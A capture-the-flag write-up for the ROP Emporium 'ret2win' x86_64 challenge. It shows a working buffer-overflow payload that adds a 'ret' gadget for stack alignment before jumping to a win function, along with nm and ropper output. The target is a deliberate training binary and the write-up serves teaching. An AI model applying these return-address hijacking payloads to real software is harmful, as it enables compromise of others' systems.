# ret2win

## Prologue

If memory serves correctly, I first completed this challenge during the halcyon
COVID lockdown days of 2020. It used to be trivial: just `echo` 40 bytes of
padding followed by the 8 byte address of `ret2win` in Little Endian order.

It barely qualified as ROP and certainly did not require a ROP *chain*.

Alas, changes in GLIBC now lead to a crash in `printf()` because of stack mis-
alignment, so a ROP chain with two links is now required to get the flag. For
more specifics, read about the
[MOVAPS issue](https://ropemporium.com/guide.html#:~:text=MOVAPS) in the
**Beginners' guide**.

```sh
$ echo -en "This used to work perfectly! I promise!!\x56\x07\x40\x00\x00\x00\x00\x00" | ./ret2win
echo -en "This used to work perfectly! I promisecat exploit.sh \x56\x07\x40\x00\x00\x00\x00\x00" | ./ret2win
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Segmentation fault         (core dumped) echo -en "This used to work perfectly! I promisecat exploit.sh \x56\x07\x40\x00\x00\x00\x00\x00" | ./ret2win
```

> [!NOTE]
> Incidentally, I wonder if I've found a bug in my terminal ^. The text
> `cat exploit.sh` was a **previous command**. That warrants further
> investigation. But I digress.

## Finding Gadgets

Following the introduction to the challenge, we can get the addresses of symbols
with `nm` and filter results to text section entries with `grep`.

```sh
$ nm ret2win | grep ' t '
00000000004005f0 t deregister_tm_clones
0000000000400660 t __do_global_dtors_aux
0000000000400690 t frame_dummy
00000000004006e8 t pwnme
0000000000400620 t register_tm_clones
0000000000400756 t ret2win
```

Jumping to `ret2win` is the end goal.

However, we also need to trigger a `ret` instruction -- or find some other way
of aligning the stack -- before `ret2win()` calls `printf()`.

The `ropper` tool makes gadget discovery easy:

```sh
$ ropper -f ret2win
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%



Gadgets
=======


0x000000000040060e: adc byte ptr [rax], ah; jmp rax;

<-- SNIP the next 100+ lines of output -->

0x0000000000400753: nop; leave; ret;
0x000000000040053e: ret;
```

## Two Gadgets FTW

Our first gadget is the `ret` at `0x000000000040053e` and the second is
`ret2win` at `0x0000000000400756`.

The final exploit payload consists of 40 bytes of padding followed by the first
gadget address and then the second gadget address -- both in Little Endian byte
order.

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDDDDDD\x3e\x05\x40\x00\x00\x00\x00\x00\x56\x07\x40\x00\x00\x00\x00\x00" | ./ret2win
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
```

Note that the flag is just a placeholder you could manually `cat` out locally.
If the challenges were remote, you'd need to craft an exploit before you could
see it. Thus, revealing the flag above is not a spoiler.
